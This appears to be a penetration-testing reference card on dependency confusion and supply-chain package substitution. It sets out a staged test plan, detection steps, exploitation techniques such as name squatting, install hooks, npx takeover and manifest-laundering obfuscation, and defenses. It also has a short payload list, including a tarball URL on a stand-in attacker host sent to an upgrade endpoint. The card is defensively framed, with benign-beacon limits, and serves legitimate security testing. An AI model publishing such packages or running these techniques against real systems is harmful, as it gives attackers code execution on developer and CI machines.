# Dependency Confusion & Supply-Chain Substitution

`pentesting-web/dependency-confusion.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/dependency-confusion.md)

> A package manager resolves an internal dependency name from a public registry instead of the intended private one (or runs install/startup hooks from a tampered release), giving the attacker code execution on dev machines, CI runners, and build agents.

## Fire when you see (fingerprints)
- Exposed manifests/lockfiles in repos or JS bundles: package.json, requirements.txt, package-lock.json, yarn.lock, pnpm-lock, go.mod, *.csproj, pom.xml, Gemfile
- Organization-specific package name prefixes/scopes: @company/*, company-*, Internal.*, private Go module paths, internal NuGet IDs
- Internal package names that are NOT registered (or are claimable) on the matching public registry (npmjs, PyPI, nuget.org, crates.io, rubygems)
- Build config mixing trust levels: pip --extra-index-url, npm registry + public fallback, Maven POM-declared repos, GOPROXY including proxy.golang.org for private paths
- CI logs containing 'The following package was not found and will be installed' or preinstall/postinstall execution
- npx <binary> invocations in scripts/CI/docs where the real package is scoped (@company/tool) but binary name is unscoped
- HTTP upgrade/install endpoints accepting a package 'target' string (e.g. POST /global/upgrade {"target":"..."})


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *do:* recover manifests/lockfiles and internal names from the target's public repos, JS bundles (bundled/transpiled `package.json`, import names), CI configs and docs; look for org scopes (`@company/*`, `company-*`, internal Go/NuGet IDs), `npx <unscoped-binary>` invocations, and any HTTP upgrade/install endpoint taking a package `target` · *expect:* ≥1 internal package name/scope observable, OR a build config mixing registries, OR an upgrade endpoint · *→* pass: P1 · fail: no internal names / mixed-trust build observable from the external vantage → class not present, stop.
- [P0.2] operator approval + engagement-unique canary names reserved before ANY publish; proxy on; OOB collaborator (DNS + HTTP) armed; recon baseline captured. Floor: publishing touches shared public registries — benign beacon only, no destructive hook, unpublish/coordinate cleanup on conclusion; operator fires the publish.

**P1 · Surface mapping**
- [P1.1] Internal package names unregistered/claimable on the matching public registry (npmjs / PyPI / nuget.org / crates.io / rubygems).
- [P1.2] Build config mixing trust levels: pip `--extra-index-url`, npm registry + public fallback, Maven POM-declared repos, GOPROXY including the public proxy for private paths.
- [P1.3] `npx <binary>` where the real package is scoped (`@company/tool`) but the binary name is unscoped and publicly unclaimed.
- [P1.4] HTTP upgrade/install endpoint accepting a package `target` string (remote-tarball spec where only a version was expected).

**P2 · Detection probes**
- [P2.1] *trigger:* an internal name found · *do:* query the matching public registry for that exact name/scope · *expect:* unregistered or claimable (available/404) → squat-able; if present, enumerate transitive/sub-dep names to hijack · *→* pass: P3 · fail: next name.
- [P2.2] *trigger:* `npx <binary>` in CI/docs/bundles · *do:* compare the binary name vs the real scoped package name and check public availability of the unscoped binary · *expect:* unscoped public name unclaimed → npx binary-takeover candidate · *→* pass: P3 · fail: next.
- [P2.3] *trigger:* upgrade endpoint present · *do:* send a benign version string vs an engagement-owned remote-tarball URL in `target` (use the `POST /global/upgrade` shape in Payloads) · *expect:* endpoint accepts a tarball URL where only a version was expected (no source validation) · *→* pass: P3 · fail: next. Floor: point only at a benign, engagement-owned tarball.

**P3 · Confirmation**
- [P3.1] *do:* publish ONE engagement-unique benign canary to the public registry for a confirmed squat-able name, carrying only an OOB-beacon hook (npm postinstall beacon, or Python `.pth`/`sitecustomize` import-time beacon — no payload); wait for the target's CI/build/dev to resolve it · *expect:* OOB callback (DNS + HTTP) from a target build agent, or CI log `The following package was not found and will be installed` / preinstall-postinstall execution · *→* pass: P4. Floor: operator fires the publish; beacon only; if egress is blocked use a DNS/error side-channel; unpublish on conclusion.
- [P3.2] *do:* for the upgrade endpoint, deliver the benign engagement tarball whose install script beacons · *expect:* OOB callback from the upgrade process = install-time code exec confirmed · *→* pass: P4.

**P4 · Exploitation ladder**
- [P4.1] *do:* read the P3 beacon's host context (benign hostname/CWD label in the DNS/HTTP payload) · *expect:* the callback proves attacker code ran on a target dev/CI/build agent · floor: capture host-context only — this is the demonstrated ceiling.
- [P4.2] STOP line: do NOT escalate the beacon to read/exfiltrate real CI secrets, cloud creds or publish tokens (card's Escalation names these) — that captures third-party secrets. Describe the secret-theft → self-propagation impact from the proven exec in the report; do not execute it. Floor: one-beacon proof, then stop.

**P5 · Escalation & chaining**
- [P5.1] chain a loopback-only upgrade endpoint to browser delivery via CSRF content-type-change (Related: `csrf-cross-site-request-forgery.md`) — show a cross-origin form POST reaches it. Floor: benign tarball, one request.
- [P5.2] name the ceiling as described-impact only: install-time RCE → secret theft → publishing further malicious releases (self-propagation); cross-ref `orm-injection.md` parseExprs first-segment-validator bypass if a validator sits in front of `target`, and deserialization/supply-chain siblings.

**P6 · Validation (8-gate) & evidence**
- [P6.1] Capture: the internal name + its public-registry availability/404, the published canary name/version + its benign-hook source, the timestamped OOB callback (DNS + HTTP with benign host-context), the CI log line if visible, raw publish + resolution evidence. Run the 8-gate. Severity = demonstrated code-exec on a target build/dev agent (the beacon), not imagined secret-theft. Record the unpublish/cleanup.

**P7 · Write-back**
- Record confirmed / refuted / blocked-by-control + evidence ref to this card's `## Live results` and engagement memory — e.g. "internal name already reserved publicly / registry blocks public fallback for internal scope → blocked-by-control" is a first-class refutation.


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** one unique-token OOB callback (DNS + HTTP) from a target build/CI/dev agent's egress, fired by an engagement-owned benign canary that the target's resolver/build actually pulled — proving attacker-published code ran install-time on a target agent. Blind (egress-filtered) is still confirmed via a DNS or error side-channel carrying the token.
- **Success shapes:** npm `preinstall`/`install`/`postinstall` beacon; Python wheel import-time `.pth`/`sitecustomize` beacon (wheels run no postinstall — impact is interpreter-startup, so even a `pip`-only env fires it); the upgrade-endpoint tarball install-script beacon (`POST /global/upgrade` with an engagement tarball URL); corroborating CI log `The following package was not found and will be installed` or a visible preinstall/postinstall line. A per-ecosystem shape missing here is how a real resolve gets logged as a miss.
- **Benign proof (floor):** a single OOB token carrying only benign host-context (hostname/CWD label); operator fires the publish, engagement-unique name/version, unpublish/coordinate cleanup on conclusion. STOP at the beacon — never escalate to read/exfiltrate real CI secrets, cloud creds or publish tokens.
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: Critical — code execution on a target build/CI/dev agent (the beacon); secret-theft → self-propagation is named as described-impact only, never demonstrated, so the band rests on the proven exec, not the imagined chain.
- **Fallback:** clean deterministic oracle (unique-token OOB callback from the target egress).

**Dedup:** mixed · collapse-by-root-cause for registry-precedence squatting (all claimable internal names under one mixed-trust resolver → one canonical finding + count of names); per-input for each distinct untrusted-package-spec endpoint (e.g. `POST /global/upgrade`) that needs its own fix (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- Enumerate internal package names by grepping repos, CI definitions, docs, shell history, bundled package.json and transpiled JS for namespaces and import names
- Check each internal name against the matching public registry: if unregistered publicly, it is squat-able; if present, look for transitive/subdependency names to hijack
- Inspect ~/.npm/_npx/ on build agents/workstations for unexpected cached packages; grep CI logs for implicit install warnings
- Enumerate 'bin' entries of internal packages and compare executable names vs actual package names (scoped-package npx confusion)
- For a suspected tampered wheel, unzip and inspect .data/purelib, *.pth, sitecustomize.py and .dist-info/RECORD without starting Python
- Compare published wheel/tarball contents against the git tag and sdist build config (source-only review misses build-only payloads)


## Exploitation
- Misspelled/typosquat name: publish malicious package matching a misspelled import (reqests vs requests) that falls through to public registry
- Nonexistent/abandoned internal name: register it publicly so the resolver fetches the attacker package
- Best-version selection: publish a higher semver (e.g. 1.0.2 vs internal 1.0.1) to a public index the resolver also queries, winning resolution
- Install-time hooks: npm preinstall/install/postinstall scripts run on npm install, npm ci, Yarn, pnpm, and CI builds (importing the lib is NOT required)
- Python wheel startup hooks: ship cook.pth / sitecustomize.py in .data/purelib so interpreter startup (even via pip in that env) executes import-time code
- npx binary-name takeover: publish public package matching an unscoped binary so npx <binary> auto-installs (--yes assumed in non-interactive CI) and runs it
- Untrusted package-spec in upgrade endpoints: supply a remote tarball URL where only a version string was expected (OpenCode POST /global/upgrade) to run install-time scripts
- Compromised legitimate release: push a malicious version via stolen maintainer/publish token; add a never-imported dependency whose only job is a lifecycle hook
- Ruby gem .yardopts --load ./evil.rb runs package-controlled code in a documentation worker


## Escalation
- CI/CD runners are high-value: hooks run before tests with access to cloud creds, package tokens, signing keys, deployment secrets
- Chain install-time RCE to secret theft then to publishing further malicious releases (self-propagation across the dependency graph)
- Loopback-only upgrade endpoints reachable via CSRF content-type-change browser delivery


## Bypasses
- npm ci still runs lifecycle scripts unless --ignore-scripts is set
- Harbor/first-segment validators bypassed because parseExprs overwrites target field (cross-ref ORM)
- Manifest laundering: hook deletes setup.js + malicious package.json, renames benign package.md back to package.json so the installed dir looks clean
- Obfuscation: reversed Base64/XOR/split C2 strings, dynamic require() of fs/os/child_process at runtime only, dropper self-deletion


## Payloads
```
package.json injected dep with "postinstall": "node setup.js"
{"target":"https://attacker.example/opencode-ai.tgz"} to POST /global/upgrade
unzip -Z1 "$wheel" | grep -E '(\.data/purelib/|\.pth$|sitecustomize\.py$)'
npx <unclaimed-binary-name> (auto-installs public package in CI)
.yardopts: --load ./evil.rb
```


## Tools
- npm/yarn/pnpm
- pip / pip-tools (pip-compile --generate-hashes)
- unzip (wheel inspection)
- ysoserial.net (unrelated; ref only)


## Notes
- Python wheels normally do NOT run arbitrary code on install; impact comes via import-time / interpreter-startup .pth hooks, not a postinstall equivalent
- Defenses that actually work: single internal namespace bound to one registry, package-to-source mapping (NuGet packageSourceMapping, Cargo source replace, Go GOPRIVATE), hash/attestation pinning, block public fallback for internal names, reserve internal names publicly, cooldown/age-gate (minimumReleaseAge)
- RECORD lists files+hashes but does NOT prove the wheel matches the git tree


## Related
- csrf-cross-site-request-forgery.md (content-type change)
- orm-injection.md (parseExprs first-segment validation bypass pattern)
- deserialization / supply-chain

